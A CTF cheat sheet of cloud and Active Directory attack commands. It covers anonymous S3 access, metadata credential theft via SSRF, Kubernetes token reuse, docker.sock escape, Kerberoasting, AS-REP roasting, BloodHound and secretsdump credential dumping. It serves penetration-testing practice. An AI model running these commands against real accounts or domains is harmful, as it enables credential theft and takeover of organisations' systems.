---
title: Cloud and Active Directory basics as seen in CTFs
category: system
tags: cloud aws s3 bucket public list aws cli --no-sign-request metadata 169.254.169.254 imds iam keys gcp azure blob kubernetes kubectl service account token docker escape active directory bloodhound kerberoast asreproast impacket getuserspns getnpusers netexec crackmapexec hashcat 13100 18200 ldap enum4
sources: https://book.hacktricks.wiki/en/pentesting-cloud/aws-security/index.html, https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Methodology%20and%20Resources, https://github.com/fortra/impacket, https://bloodhound.specterops.io/, https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/index.html, https://docs.aws.amazon.com/cli/latest/reference/s3/
author: researcher
---

# Cloud and Active Directory basics as seen in CTFs

Scope reminder: only use these against hosts, buckets and accounts the challenge gives you.

## Public S3 buckets and leaked keys
**When you see:** `*.s3.amazonaws.com` URLs, bucket names in source code, `AKIA...` access keys.
```bash
aws s3 ls s3://BUCKET --no-sign-request                 # anonymous listing
aws s3 cp s3://BUCKET/flag.txt - --no-sign-request
aws s3api list-object-versions --bucket BUCKET --no-sign-request   # deleted/old versions often hold the flag
aws configure --profile ctf   # leaked keys -> aws sts get-caller-identity --profile ctf ; then list what that identity can do
```
Also check git history and `.env` files in the challenge for keys.

## Instance metadata via SSRF
```bash
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/          # IMDSv1
TOKEN=$(curl -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 60')   # IMDSv2
curl -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/   # GCP
```

## Containers and Kubernetes
```bash
cat /var/run/secrets/kubernetes.io/serviceaccount/token     # inside a pod
kubectl --token=$T --server=https://K8S:6443 --insecure-skip-tls-verify auth can-i --list
ls -la /.dockerenv ; ls /var/run/docker.sock                 # docker.sock mounted -> docker run -v /:/host ... chroot /host
```

## Active Directory quick path
```bash
netexec smb DC -u '' -p '' --shares ; enum4linux-ng DC       # null session
GetNPUsers.py DOMAIN/ -usersfile users.txt -no-pass -dc-ip DC   # AS-REP roast -> hashcat -m 18200
GetUserSPNs.py DOMAIN/user:pass -dc-ip DC -request              # Kerberoast   -> hashcat -m 13100
bloodhound-python -d DOMAIN -u user -p pass -c All -ns DC       # then load the zip in BloodHound, "Shortest path to Domain Admins"
secretsdump.py DOMAIN/user:pass@DC                              # if you reach DCSync rights
```
**Pitfalls:** Kerberos needs the clock in sync with the DC (`ntpdate DC` / `faketime`), and the domain name in `/etc/hosts`.
